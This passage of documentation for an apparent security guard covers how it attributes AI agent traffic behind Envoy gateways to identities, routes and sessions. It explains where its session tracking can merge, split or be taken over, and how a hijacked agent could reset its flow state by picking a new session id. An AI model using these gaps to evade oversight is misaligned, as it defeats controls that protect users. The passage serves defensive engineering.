session only until the new session has traffic of its own, such as a
scanned prompt; after that only the values in that session's own history
are tracked. Signed session claims do not have this limit. It also has
these:

- Without the flag, an agent with no session keeps one flow state for all
  its traffic; with it, the state is split by connection. A connection pool
  or an HTTP/2 connection that several tasks share merges them; one task
  over several connections splits.
- The Envoy instance is the address the guard sees. Envoys behind one
  address (a NAT, a proxy or a sidecar between Envoy and the guard, or two
  local Envoys over loopback or a Unix socket) are one instance to it, and
  two of their connections share a session when `connection.id` and the
  client's address and port all match.
- `connection.id` starts again when Envoy restarts. A new Envoy pod with a
  reused address can repeat an earlier id, which takes over that session's
  state when the client address and port match too.
- A proxy in front of the gateway that pools connections merges the tasks
  of each agent behind it (identities stay apart).
- Istio ambient waypoints are not covered: what a waypoint sends as these
  attributes was not measured, and the guard trusts a waypoint only with
  ext_proc mTLS.

**Route and server.** The route (GatewayPolicy `targetRef`: profile, MCP
authorization, token budget, credential audience) is Envoy's
`xds.route_name` attribute, or `xds.virtual_host_name` when the route has no
name. The server (AgentPolicy `server`, the A2A peer) is `xds.cluster_name`,
or the route when Envoy sends no cluster. Envoy sends them in
`ProcessingRequest.attributes` when the ext_proc filter lists them in
`request_attributes` (implemented in Envoy 1.30.0, changelog, 2024-04-16;
`xds.virtual_host_name` from 1.33.0, changelog, 2025-01-14). A name Envoy
Gateway generates, `httproute/<namespace>/<name>/rule/<i>/...`, is keyed as
`<namespace>/<name>`; a GatewayPolicy matches its `targetRef` and
`<its namespace>/<targetRef>`. `:authority` is not used for either.
`-trust-gateway-headers` reads `x-cigua-route` and `x-cigua-peer` for a
gateway that sends no attributes, only from the trusted peer, and only where
the attribute is missing. The guard reads attributes from any peer: a peer
without the gateway's certificate has no identity, so the route it names
cannot mint a credential or spend an approval; it only picks the profile
that inspects its own request.

**The gateway's side.**

- Standalone Envoy (`deploy/envoy/envoy-extproc.yaml`): `request_attributes`,
  a `header_mutation` filter before ext_proc that removes client copies of
  `x-cigua-route` and `x-cigua-peer` and overwrites the identity header,
  `forward_client_cert_details: SANITIZE_SET`, and an `UpstreamTlsContext`
  to the guard with the gateway certificate and the guard's SPIFFE id as
  the only accepted SAN. The guard accepts TLS 1.3 only, and Envoy's TLS
  client stops at TLS 1.2 unless told otherwise (`tls_maximum_protocol_version`:
  "By default, it's `TLSv1_2` for clients", Envoy 1.40.2 API, 2026-10-27),
  so the config sets TLS 1.3.
- Envoy Gateway v1.10.0 (2026-11-06,
  `deploy/gateway/envoy-gateway/gateway.yaml`): its EnvoyExtensionPolicy
  accepts only `xds.route_*` among the xDS attributes
  (`api/v1alpha1/ext_proc_types.go`, v1.10.0), so the server is the route,
  `<namespace>/<HTTPRoute>`. A ClientTrafficPolicy `earlyRequestHeaders`
  rule (Envoy Gateway v1.2.0, 2024-11-06) removes client copies before
  routing and before every HTTP filter. An HTTPRoute `RequestHeaderModifier`
  does not work for policy inputs: Envoy applies it after ext_proc, so the
  guard saw the client's `x-cigua-route` and never the modifier's
  (`hack/e2e/gateway-inputs.sh`, Envoy Gateway v1.10.0, 2026-12-07).
  `EnvoyProxy.spec.backendTLS.clientCertificateRef` (Envoy Gateway v1.1.0,
  2024-07-23) presents the gateway's certificate, and a BackendTLSPolicy
  accepts only the guard's SPIFFE id. Envoy Gateway v1.10.0 delivers that
  certificate to Envoy only when a route of the Gateway has a TLS backend
  (issue #9726, open on 2026-12-07); with plaintext backends only, ext_proc
  fails closed. The e2e checks both cases.
- Chart: `guard.extprocTLS.enabled` with `guard.extprocTLS.gatewayID`
  ([install](install.md#guard-edge-mtls)).

Tests: `TestExtprocListener`, `TestExtprocMutualTLS`, `TestPeerTrust`,
`TestIdentity`, `TestGatewayInputs`, `TestSPIFFEFromXFCC`,
`hack/chart-extproc-tls-test.sh`, and `hack/e2e/gateway-inputs.sh` on both
shipped configs.

## Identity

The guard reads the caller's SPIFFE id from Envoy's `x-forwarded-client-cert`
(mTLS between the agent and Envoy), or from `--identity-header`, a header
the gateway sets from authentication (e.g. Envoy Gateway JWT
`claimToHeaders`). Both are read only from the trusted gateway peer (above).
The chart leaves the header off: `guard.identityHeader` is empty by default (B190). Set it only
when the gateway overwrites that header on every request, including requests
whose token lacks the claim. With Envoy Gateway's `claimToHeaders` that needs
Envoy 1.40.0 or later. Before 1.40.0, `jwt_authn` removed `claim_to_headers`
headers "only inside the matched verifier". A request that skipped
verification, or that another provider authenticated, kept the client's own
value (Envoy 1.40.0 changelog, 2026-10-13). Keep the runtime guard
`envoy.reloadable_features.jwt_authn_sanitize_payload_headers_filter_wide`
at its default, `true`. Envoy Gateway v1.10.0 (2026-11-06) runs Envoy
1.40.2. Do not use the header with an older Envoy Gateway.

An identity matches an AgentPolicy only when it is a SPIFFE id as the SPIFFE
ID standard defines it (B192): the `spiffe://` scheme in lower case, a lower
case trust domain, path segments of letters, digits, `.`, `-` and `_`, no
empty, `.` or `..` segment, no trailing `/`, no percent-encoding, and at
most 2048 bytes. Any other identity, an empty one included, matches no
policy, not even `agents: ["*"]`. Under `-require-agent-policy` (the
default) its tool calls are blocked as `CG-AG-004`. An A2A peer that is not a
SPIFFE id is not an allowed peer. In a policy, `agents` and `allowedPeers`
take SPIFFE ids, `*`, `spiffe://*`, or a SPIFFE id followed by `*` or `/*`.
A glob is allowed only at the end. `agents: []` is refused.

## Session identity

Flow control, plans, approvals and session-bound grants are kept per agent
and session, so the session id must not be the agent's choice: a hijacked
agent could pick a new id and start clean (B158,
[ADR-0044](adr/0044-session-identity.md)). The guard takes it from the
first of these that applies:

| Source | Where | Configure |
|---|---|---|
| Session claim | `X-Cigua-Session-Claim`, signed by the framework hook (`SessionSigner` in the Python, Go and TypeScript SDKs) | AgentPolicy `spec.sessionKeys: [KEY_ID]`; the key file `KEY_ID` in `-session-keys DIR` (Helm `guard.sessionKeysSecret`) |
| Gateway | the header `-session-header NAME` names (Helm `guard.sessionHeader`); ext_proc only | the gateway copies a verified JWT `sid` into it |
| Key | the Scan API key's task binding (`name=token@spiffe://...#task`) | `CIGUA_API_KEYS` |
| Client | `X-Cigua-Session`, the `session` field or attribute | AgentPolicy `spec.sessionSource: client` |

- Under the default `sessionSource: verified` the client's own id is
  ignored and the call has no session. An identity that no AgentPolicy
  covers keeps the client's id (flow control, plans, approvals and grants
  need a policy; multi-turn assessment keys on it). If the policy names `sessionKeys`,
  a call without a claim is `unsigned`: its flow state is never known, so
  dropping the claim gains nothing.
- A claim the policy's keys cannot verify is refused with 403 on every
  path (ext_proc, the local guard, the Scan API) and never read as "no
  claim". The guard removes `X-Cigua-Session-Claim` before it forwards the
  request upstream.
- Every decision records `session_source`, and `unknown_session` when it
  applies ([search](query.md#fields)).
- After the agent has read untrusted content, a privileged or egress call in
  a session the guard has never seen is held (flow `approve`) or blocked
  (flow `strict`) as `unknown_session`. The session becomes known through
  its own traffic, for example the user's prompt scanned in it. A parent
  session does not make it known.
- Without a session id, a prompt-injection finding in untrusted content blocks
  instead of [restricting the session](#prompt-injection-who-wrote-the-text).
- A2A contexts and tasks belong to the identity that first used them, from
  any of its sessions. AgentPolicy `spec.a2aBinding: session` binds them
  to that identity's session: another session is blocked as `CG-AG-005`,
  and an exchange that names an A2A id needs a verified session (claim,
  gateway, connection or key; B236, [ADR-0048](adr/0048-a2a-ids-bound-to-identity.md#amendment-2-2026-12-10-binding-per-verified-session-b236)).
  A delegate the owner's policy lists (`spec.a2a.delegates`) uses them
  from any of its own sessions.
- `cigua-guard -session-from-connection` (chart
  `guard.sessionFromConnection`, off by default) takes the gateway's
  downstream connection as the session where no claim or session header
  gave one. See [the connection as a session](#the-connection-as-a-session).
- A sub-agent's parent session counts when the claim signs it (`act`, with
  the root session in `txn`), under `sessionSource: client`, or in a
  gateway or key session when the caller's identity was already recorded
  in it. A claim's parent of another identity needs that identity's
  AgentPolicy to list the claim's key. A client-named parent is otherwise
  ignored. Decisions record `parent_source`: `claim`, `client`, `seen`, or
  `unsigned`, `client_ignored`, `unseen` (B235). `/v1/plans` takes its
  session like `/v1/toolcall`.
- The earlier actors a claim nests inside `act` (the parent's parent, and
  so on) count like the parent, each checked as the parent is, at most
  four actors in all; a longer chain is refused with 403, so no ancestor is
  left out unseen. A refusal names the actor by its path (`act`,
  `act.act`, ...; B474). A grandchild is therefore held by untrusted content the
  root read even when its parent never recorded it. Decisions record
  `parent_agent`, `parent_session` and `root_session` (the claim's `txn`),
  all searchable (B303).

A session key is at least 32 bytes and lives in a Secret, one entry per key;
the entry name is the key id. The guard and the SDKs drop only ASCII white
space around a key (a trailing newline, for example); other white space,
such as U+00A0, is part of the key (B483):

```sh
kubectl -n cigua-system create secret generic cigua-session-keys \
  --from-literal=hook-2026="$(openssl rand -base64 48)"
helm upgrade cigua deploy/helm/cigua --reuse-values --set guard.sessionKeysSecret=cigua-session-keys
```

Give the hook the same value as `CIGUA_SESSION_KEY` and the id as
`CIGUA_SESSION_KEY_ID`, where the model cannot read them. To rotate a key,
add a new key, list both ids in `sessionKeys`, move the hooks to the new
key, then remove the old one. The guard reads the key directory at start,
so restart it after a change.

With a gateway, Envoy Gateway's `claimToHeaders` can copy the token's `sid`
claim in the same `SecurityPolicy` that sets the identity header
(`deploy/gateway/envoy-gateway/gateway.yaml`):

```yaml
claimToHeaders:
  - {claim: sub, header: x-cigua-agent}
  - {claim: sid, header: x-cigua-gateway-session}
```

and the guard reads it with `-session-header x-cigua-gateway-session`. The
same rule applies as for `--identity-header` above: set it only when the
gateway overwrites the header on every request, which with `claimToHeaders`
needs Envoy 1.40.0 or later. Never name `x-cigua-session`, which clients
set themselves.

## Other gateways (AAIF)

- **Agent Router** (Envoy-based, formerly Envoy AI Gateway) and
  **agentgateway** speak the standard Envoy `ext_proc` protocol: point their
  external-processing configuration at `cigua-guard:9002` with buffered
  request/response bodies. Not yet exercised in CI (open item).
- **Istio ambient**: a waypoint calls the guard through an `EnvoyFilter`.
  `hack/e2e/components.sh istio` runs it (1.31.5 and 1.32.1, 2026-12-29):
  a prompt with an SQL injection is blocked at the waypoint, an ordinary one
  passes, and with no guard the waypoint answers 500. The filter in that
  script is the one to start from. What it needs:
  - `targetRefs` naming the waypoint `Gateway`, and a match on the listener
    `main_internal`. Without the listener name the filter also lands on the
    listener that ends the HBONE CONNECT, and requests are reset.
  - `grpc_service.google_grpc` with the guard's Service address: a waypoint
    takes no cluster that an `EnvoyFilter` adds, and `envoy_grpc` then fails
    every request with "Cluster not available".
  - `failure_mode_allow: false`, buffered bodies, and in the chart
    `guard.networkPolicy.extprocFrom` naming the waypoint's pods.
  - The connection from the waypoint to the guard is plain gRPC, not HBONE
    (ztunnel records no mesh identity for it), so the guard does content
    inspection only and trusts no header from it. Under
    `networkPolicies.ambient` see [install](install.md) for who else
    reaches port 9002.
  - `EnvoyFilter` patches Envoy's configuration directly, which Istio warns
    may break on an upgrade: run the script against the version you move to.
    Not run: a route-specific profile, a streamed reply, and ext_proc with
    `guard.extprocTLS` from a waypoint.

## Try it

```sh
hack/e2e/phase4-guard.sh   # Envoy + guard + Coraza/CRS + Presidio + HF models + mock LLM
```
